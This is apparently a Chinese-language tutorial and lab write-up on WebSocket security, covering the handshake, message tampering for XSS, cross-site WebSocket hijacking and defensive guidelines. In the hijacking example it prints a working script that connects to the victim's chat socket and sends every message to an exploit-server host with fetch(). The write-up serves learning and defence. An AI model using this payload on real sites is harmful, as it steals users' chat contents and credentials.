---
title: WebSocket 安全
date: 2026_12_10
---
# WebSockets 安全

## 为什么需要 WebSockets

### HTTP 是请求-响应模型
http是后端无法主动给前端发信息的，只有前端主动向后端询问，后端才能返回响应。

### 轮询：短轮询与长轮询
所以如果有一个业务需要后端主动向前端发送数据，最简单的就是以轮询的方式，轮询分为长轮询和短轮询。
短轮询就是在相隔较短的时间内，前端自动向后端发送请求，内容是问后端有没有信息要给前端提供。这个短轮询时间间隔短，请求多，所以出现了长轮询。
长轮询也是前端主动发送请求，不过后端收到请求之后不会马上响应，而是等一下，看看是否真的没有要提供的数据，然后到时间后就返回响应，有数据就包含数据，没有就没有。

### 轮询的代价
但无论短轮询或长轮询本质都是http请求：短轮询是请求数量多导致负载高；长轮询请求数少了，但每条请求被服务端挂起不返回，一直占着连接和线程，用户一多耗的是并发连接。

### WebSocket
所以为了解决这一痛点，就出现了web socket，这样就可以后端主动发包，省掉反复建连和重复请求头；压力不是消失了，而是每用户要维持一条长连接，占内存和文件描述符。

## WebSocket 连接是如何建立的？

### ws 与 wss 的区别

WebSocket 分为 ws 和 wss，区别是 ws 是明文传输，wss 是 TLS 加密传输（两者都基于 TCP）。

### 客户端创建

WebSocket 连接通常通过客户端 JavaScript 创建，具体如下：

​```js
var ws = new WebSocket("wss://normal-website.com/chat");
​```

### 握手的过程

为了建立连接，浏览器和服务器会通过 HTTP 进行 WebSocket 握手。浏览器会发出如下 WebSocket 握手请求：

​```http
GET /chat HTTP/1.1
Host: normal-website.com
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=KOsEJNuflw4Rd9BDNrVmvwBF9rEijeE2
Upgrade: websocket
​```

如果服务器接受连接，它会返回如下 WebSocket 握手响应：

​```http
HTTP/1.1 101 Switching Protocols
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Accept: 0FFP+2nmNIf/h+4BP36k9uzrYGk=
​```

此时，网络连接保持开放状态，可用于双向发送 WebSocket 消息。

## WebSockets 漏洞


### 例1：操控WebSocket
将聊天时发送的ws抓包，然后修改其中内容，导致对方收到xss payload

![2026_11_29_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_14_1.png)



### 执行跨站点 WebSocket 劫持攻击
由于跨站点 WebSocket 劫持攻击本质上是 WebSocket 握手中的 CSRF 漏洞，执行攻击的第一步是审查应用程序执行的 WebSocket 握手，并判断这些握手是否受到 CSRF 保护。
就 CSRF 攻击的常规条件而言，你通常需要找到一条握手消息，该消息完全依赖 HTTP cookie 进行会话处理，并且在请求参数中不使用任何令牌或其他不可预测的值。
例如，以下 WebSocket 握手请求很可能受到 CSRF 攻击，因为唯一的会话令牌通过 cookie 传输：
```http
GET /chat HTTP/1.1
Host: normal-website.com
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=KOsEJNuflw4Rd9BDNrVmvwBF9rEijeE2
Upgrade: websocket
```
### 例2：跨站点 WebSocket 劫持
该题是没有做csrf防御，导致受害者的浏览器可以发起对目标网页WebSocket连接，用户点击攻击者 exploit server 上的页面 URL，然后触发其中payload，建立连接，利用READY获取所有聊天内容。获得用户账号密码

![2026_11_29_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_14_2.png)

```js
<script>
    var ws = new WebSocket('wss://0afa001d04bb0b8f813dd57a0051001c.web-security-academy.net/chat');
    ws.onopen = function() {
        ws.send("READY");
    };
    ws.onmessage = function(event) {
        fetch('https://exploit-0af1004704340b708197d49301fc00b8.exploit-server.net/exploit?d='
              + encodeURIComponent(event.data));
    };
</script>
```

![2026_11_29_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_14_3.png)

![2026_11_29_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_14_4.png)

## 如何保护 WebSocket 连接
为尽量减少 WebSockets 出现的安全漏洞风险，请遵循以下指南：
- 使用协议（基于 TLS 的 WebSockets）。wss://
- 硬编码 WebSockets 端点的 URL，当然不要在这个 URL 里包含用户可控的数据。
- 保护 WebSocket 握手消息免受 CSRF 侵害，以避免跨站点 WebSocket 劫持漏洞。
- 将通过 WebSocket 接收的数据双向视为不可信。在服务器端和客户端端安全处理数据，以防止基于输入的漏洞，如 SQL 注入和跨站脚本。
